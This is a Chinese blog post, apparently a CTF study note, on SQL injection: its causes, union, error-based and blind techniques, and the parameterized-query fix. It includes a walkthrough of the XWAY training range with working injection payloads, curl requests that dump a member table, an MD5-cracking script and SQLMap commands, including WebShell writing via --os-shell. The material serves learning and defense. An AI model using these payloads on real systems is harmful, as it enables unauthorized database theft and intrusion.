---
title: "Web 安全入门笔记（下）：SQL 注入核心原理、无回显思维与 XWAY 靶场复盘"
shortTitle: "Web 安全（下）：SQL 注入与靶场复盘"
date: "2026-07-17 22:00:00"
description: "系统梳理 SQL 注入的成因本质（数据与代码边界失守）、闭合判定与联合查询四步法、报错/布尔/时间盲注原理、二次注入等隐蔽输入面、参数化查询根治方案，以及墨者 XWAY 靶场的完整打靶复盘与 SQLMap 常用参数速记"
tags: ["Web", "Writeup"]
category: "CTF / Web & Misc"
order: 3
draft: false
---

上一篇把 HTTP/HTTPS 协议、工具和信息收集的底盘搭好了，这一篇专门整理暑假花精力最多的一块主菜：**SQL 注入（SQLi）的底层逻辑、无回显场景的推理方法、防御根治思路，以及一道经典练习靶场（XWAY 管理系统）的完整思路复盘**

学完这一轮最深的一条体会其实跟做逆向很像——**不要瞎猜玄学 Payload，而是按步骤缩小不确定性，让系统自己一点点把内部规则暴露出来**

---

## 一、先立本质：SQL 注入到底是怎么发生的？

一句话说透：**应用把本该只当“数据”处理的外部输入，直接用字符串拼接塞进了“SQL 指令”里，导致数据越界变成了代码**

最常见的漏洞代码往往朴素得离谱：

```php
// 危险写法：直接拼接用户输入
$sql = "SELECT id, title, content FROM notice WHERE id = " . $_GET['id'];
```

只要开发没有做类型强转或参数化预编译，外部传入的逻辑运算符和关键字就会被数据库解析引擎一并执行，从读取任意表数据一路波及到业务权限失守

---

## 二、联合查询（UNION）标准四步思维流

在页面存在数据回显的靶场里，手工分析一定要严格按四步走——**千万别跳步**，跳步最容易让人误判成“没漏洞”，其实只是第一步闭合方式猜错了：

### 2.1 第一步：确认输入进 SQL + 判定闭合方式

- **粗探**：在可疑参数后追加单引号 `'`，页面如果直接吐出 `MySQL syntax error` 之类的语法错误，说明输入被带进了数据库，大概率存在注入点
- **数字型**：没有闭合符号，直接拼逻辑运算符做恒真 / 恒假对比——

```sql
?id=1 and 1=1      -- 页面正常展示
?id=1 and 1=2      -- 页面异常 / 正文变空 → 参数以数值直接参与拼接
```

- **字符型**：后端用引号包裹了参数，就要先闭合前边界、再注释掉后半句残余语法（注意：`--+` 里的 `+` 是 **URL 查询串**里的空格编码，裸写进 SQL 引擎时其实是 `-- ` 加一个真实空格）——

```sql
?id=1' and 1=1 --+     -- 单引号闭合，--+ 或 # 注释掉残余
?id=1" and 1=1 --+     -- 双引号闭合
```

- **非主流闭合**：别默认只有引号——比如 `?id=22` 处的真实语句是 `WHERE id=(22)`，就得构造 `?id=22) and 1=1 --+` 把括号一起闭合，否则无论怎么注都是语法错误

### 2.2 第二步：`order by` 锁定列数

`UNION` 要求前后两条 `SELECT` 返回的列数严格一致，用 `order by N`（或 `group by N`）递增试探报错临界点：

```sql
?id=1 order by 4    -- 正常
?id=1 order by 5    -- 报错 → 真实列数就是 4
```

### 2.3 第三步：制造空集，暴露回显位

必须让前半句原查询失效（把 `id=1` 改成不存在的负数或极大值），否则原结果会占住前端显示坑位，我们注入的结果根本挤不上去：

```sql
?id=-1 union select 1,2,3,4
-- 页面上渲染出 "2" 和 "3" → 第 2、3 列就是回显位
```

### 2.4 第四步：顺 `information_schema` 逐层拖数据

```sql
-- 库名与版本
?id=-1 union select 1,database(),version(),4

-- 爆表名：group_concat 一次性拼接全部表
?id=-1 union select 1,group_concat(table_name),3,4
from information_schema.tables where table_schema=database()

-- 爆列名：表名转十六进制（0x7573657273 即 users）避开引号转义
?id=-1 union select 1,group_concat(column_name),3,4
from information_schema.columns
where table_schema=database() and table_name=0x7573657273

-- 终极提取：0x3a 是冒号 : 的十六进制，用来分隔账号密码
?id=-1 union select 1,group_concat(username,0x3a,password),3,4 from users
```

三个高频避坑点：

- **多库同名表干扰**：真实服务器上不同库里可能有同名表，查表名 / 列名必须加 `where table_schema = database()` 限定当前库
- **长数据截断**：`group_concat` 拼接过长会被长度限制掐断（Flag 显示一半就断），拼上十六进制分隔符 `0x7e`（波浪号 `~`）区分字段，再配合 `substr(字符串, 起始位置, 长度)` 逐块切出来读
- **字符集乱码**：数据库默认字符集与前端不一致时全是乱码，优先确认表字段编码，UTF-8 站点用 `convert(关键字段 using utf8mb4)`（仅少数老旧双层编码的 latin1 表才套 `using latin1`）

---

## 三、没有直接回显怎么办？报错与盲注原理

当页面压根不展示联合查询结果时，就要切换观察信道：

| 类型 | 触发前提 | 核心原理 |
| --- | --- | --- |
| **报错注入** | 页面把数据库运行时报错原文直接吐到前端 | 故意构造非法参数触发解析函数异常（如 MySQL 的 XML XPath 校验），迫使错误信息夹带出子查询片段（通常受限于 32 字符长度，需配合切片分批读） |
| **布尔盲注** | 无报错无回显，但页面存在“真/假”两种不同状态 | 把问题拆成一连串是非题（先判长度，再用二分法逐位判定字符 ASCII 码范围） |
| **时间盲注** | 终极黑盒：页面内容对真假条件完全无差异 | 用条件延迟把真/假差异映射到响应耗时上，通过观察响应是否明显停顿来判断条件真伪 |

具体到语法层面，三种信道各有一套标配：

### 3.1 报错注入：让报错信息“夹带”数据

主要利用 MySQL 的 XML 解析函数 `updatexml()` / `extractvalue()`——它们要求传入合法的 XPath 格式，故意塞进非法字符（`0x7e` 波浪号）就会解析崩溃，并把拼接进去的子查询结果一并吐进报错原文：

```sql
and updatexml(1, concat(0x7e, (select database()), 0x7e), 1)
```

报错回显通常被限制在 **32 字符**以内，所以要配合 `limit 0,1` 逐行、`substr()` 逐位，像蚂蚁搬家一样分批读

### 3.2 布尔盲注：把数据拆成一连串是非题

标配三件套：`length()` 判长度、`substr()` 截单字符、`ascii()` 转数字，再用二分逻辑逐位逼近：

```sql
and ascii(substr((select database()),1,1)) > 100
-- 页面正常 → 第一个字符的 ASCII 码大于 100；页面异常 → 不大于
```

纯手工猜太慢，抓包丢进 Burp Suite 的 Intruder 模块挂字典自动化跑

### 3.3 时间盲注：响应耗时就是真值表

页面连真假差异都没有时，用 `sleep()` 配 `if()` 把条件真伪映射到响应时间上：

```sql
and if(ascii(substr((select database()),1,1))=97, sleep(5), 0)
```

发包后过了 5 秒才返回 = 猜对（条件为真执行了 sleep）；瞬间返回 = 猜错，闭着眼睛靠延迟把整串数据“摸”出来

---

## 四、容易被忽略的隐蔽输入面与根治防御

### 4.1 输入点绝不只在 URL 的 `?id=1`

- **POST 表单与登录接口**：同样直接拼接进 `WHERE` 条件
- **HTTP 请求头与 Cookie**：不少系统会把访客的 `User-Agent`、`Referer`、`X-Forwarded-For` 或 `Cookie` 写进审计日志表，同样可能触发注入
- **二次注入（Second-Order SQLi）**：最隐蔽的一类——**存进去时做了转义看起来安全，但后续另一处业务直接从数据库读出原值再拼进新 SQL 时引爆**，所以安全编码不能只守“入口转义”，必须守住“每一次 SQL 执行”

### 4.2 根本修复方案：参数化查询（Prepared Statements）

靠黑名单过滤关键字（删 `union`、拦空格）永远是治标不治本的猫鼠游戏，真正从根源上消灭 SQL 注入的手段只有一条：**使用参数化查询 / 预编译语句（如 PHP PDO、Java `PreparedStatement`）**

预编译会把 SQL 语法树结构提前固定下来，用户输入只作为纯参数值绑定进去，无论里面带多少单引号或关键字，数据库引擎都绝不会再把它当指令解析

---

## 五、靶场实战复盘：XWAY 科技管理系统 V3.0

这道练习靶场是我印象最深的一题——它教会的不是什么花哨语法，而是一个特别关键的 Web 判断习惯：**别被首页大大的登录框吸走全部注意力**

### 5.1 绕开“正门”，在不起眼的通知里找到入口

打开首页左边是 MySQL 图标，右边摆着很显眼的后台登录框（`login.php`），底下滚着一条不起眼的通知链接：`new_list.php?id=1`

先按常规在登录框试了几组常见弱口令和基础引号测试：

```html
<form action="login.php" method="post">
  <input type="text" name="name">
  <input type="password" name="password">
</form>
```

```bash
curl -i -sS -X POST "http://119.3.165.128:42004/login.php" \
  -d "name=admin&password=admin"

curl -i -sS -X POST "http://119.3.165.128:42004/login.php" \
  -d "name=admin%27--+&password=x"
```

返回的清一色是：

```html
<script>alert("账号或密码错误");window.history.back();</script>
```

登录框这条路没有给任何多余回声——注意：**没开不代表它安全，只是暂时没有显眼的回声**，于是果断掉头去看通知详情页 `new_list.php?id=1`（靶场实例 IP 是训练平台临时分配的，过期后不可访问，下面的请求重点在还原流程）

### 5.2 按流程一步步拆解

1. **布尔差异确认数字型**：`id=1` 附加恒真条件时标题和正文正常展示，换成恒假条件后页面框架仍在、标题和正文直接变空；补单引号直接返回 `500`——数据库在背后明明白白点头承认参数进 SQL 了：

```bash
curl "http://119.3.165.128:42004/new_list.php?id=1%20and%201=1"   # 正常
curl "http://119.3.165.128:42004/new_list.php?id=1%20and%201=2"   # 正文变空
curl -i "http://119.3.165.128:42004/new_list.php?id=1%27"          # 500
```

2. **锁定列数与回显位**：`order by 4` 正常、`order by 5` 报错，确认共 4 列；用负 ID 配合 4 列联合查询，页面 `<div class="title">` 与 `<div class="content">` 分别回显第 2、3 列：

```bash
curl "http://119.3.165.128:42004/new_list.php?id=1%20order%20by%204"     # 正常
curl -i "http://119.3.165.128:42004/new_list.php?id=1%20order%20by%205"  # 报错
curl "http://119.3.165.128:42004/new_list.php?id=-1%20union%20select%201,2,3,4"
```

```html
<div class="title">2</div>
<div class="content">3</div>
```

3. **梳理库表结构**：顺着 `information_schema` 一层层掀——

```sql
-1 union select 1,database(),version(),4
-- mozhe_Discuz_StormGroup / 5.7.22-0ubuntu0.16.04.1

-1 union select 1,user(),@@version_comment,4
-- root@localhost / (Ubuntu)  ——业务系统老实写着“科技管理系统”，数据库用户却是 root，CTF 的美德、现实的悲歌

-1 union select 1,group_concat(table_name),3,4
from information_schema.tables where table_schema=database()
-- StormGroup_member,notice

-1 union select 1,group_concat(column_name),3,4
from information_schema.columns
where table_schema=database() and table_name=0x53746f726d47726f75705f6d656d626572
-- id,name,password,status（0x5374... 是 StormGroup_member 的 hex，顺手避开单引号转义干扰）
```

4. **提取哈希与本地口令核验**：dump 成员表，`0x3a`（冒号）分隔字段、`0x7c`（竖线）分隔记录——

```sql
-1 union select 1,
group_concat(id,0x3a,name,0x3a,password,0x3a,status separator 0x7c),
3,4
from StormGroup_member
-- 1:mozhe:356f589a7df439f6f744ff19bb8092c0:0|1:mozhe:7d62a09f598662ce52495a7b49467973:1
```

表里查出两条名为 `mozhe` 的记录，一条 `status = 0`（禁用态），一条 `status = 1`（启用态），对应 32 位 MD5 摘要 `7d62a09f598662ce52495a7b49467973`；中间还想直接从登录框注入绕过验证，也被挡了回来：

```bash
curl -i -sS -X POST "http://119.3.165.128:42004/login.php" \
  -d "name=mozhe%27--+&password=x"

curl -i -sS -X POST "http://119.3.165.128:42004/login.php" \
  -d "name=mozhe&password=%27%20or%201%23"
```

门不让走，那就不跟门吵——写一小段本地 Python 字典核验 6 位纯数字空间，不到 1 秒便命中了 `status = 1` 那条记录对应的明文口令 `173692`：

```python
import hashlib

target = "7d62a09f598662ce52495a7b49467973"
for i in range(1_000_000):
    s = f"{i:06d}"
    if hashlib.md5(s.encode()).hexdigest() == target:
        print("matched:", s)  # 173692
        break
```

5. **登录闭环**：带着 `mozhe` / `173692` 回到 `login.php` 成功登入后台：

```bash
curl -i -sS -X POST "http://119.3.165.128:42004/login.php" \
  -d "name=mozhe&password=173692"
```

```html
<div class="key">
恭喜你mozhe成功登录用户管理后台，KEY：mozhed2832f1652d3b82b1d68bcb05e5
</div>
```

不是看到哈希就结束，不是猜到 MD5 就结束——拿原站点验证登录成功、看到 KEY 出现在页面上，才算真的闭环

---

## 六、附：SQLMap 常用参数速记

手工流程走通之后，也得认识一下自动化武器——SQLMap 是渗透测试里的“狙击步枪”，效率极高，但乱开火轻则把靶机打成宕机，重则直接吃上“国家饭”，只准在授权环境里开火：

```bash
# 探测注入点（--batch 所有交互提示自动确认，适合挂机跑）
sqlmap -u "http://target.com/page?id=1" --batch

# 分层提取：库 → 表 → 列
sqlmap -u "http://target.com/page?id=1" --dbs
sqlmap -u "http://target.com/page?id=1" -D 库名 --tables
sqlmap -u "http://target.com/page?id=1" -D 库名 -T 表名 --columns
```

- **POST 注入**：`--data="user=admin&pass=123"` 直接指定请求体；实战最常用的是把 Burp 抓到的完整请求包存成 `1.txt`，然后 `sqlmap -r 1.txt`——Header、Cookie 里藏得再深的注入点也会被一并解析出来
- **`--dump` 红线**：真实商业渗透里严禁全量拖库——既会触发海量网络 IO 告警，也可能把目标库打成拒绝服务，更是严重触碰法律红线；合规做法是**最多提取管理员表前 1~2 条数据证明危害即停**
- **`--sql-shell`**：交互式 SQL 终端，能直接执行 SQL 语句查数据，但到不了操作系统层
- **`--os-shell`**：终极提权——利用 MySQL 的 `into outfile` 往网站物理目录写一个能执行系统命令的 WebShell，先决条件是 DBA 权限、`secure_file_priv` 未限制，且知道 Web 根目录绝对路径（phpinfo 泄露的 `DOCUMENT_ROOT` 就是干这个用的）

---

## 七、回头看：Web 入门主线收束

把这两篇 Web 笔记串到一起，其实主线特别清爽：

1. **协议层是观察窗口**：状态码、Header、Cookie、Referer 本身只是通信字段，但在安全视角下全是身份、来源和信任边界的线索
2. **信息收集决定上半场**：源码注释、备份文件、配置探针、目录遍历和历史解析记录，常常比硬碰硬更早指明入口
3. **验证信任点而不是乱试**：登录风控看它绑了什么维度，SQL 注入看它如何拼接与闭合；不要死盯最显眼的正门，旁边的参数一旦在恒假条件里突然沉默——**沉默本身，就是回显**

最后留一句给自己的小总结：在 Web 里，只要系统还有回声，藏在背后的规则迟早都会浮出来
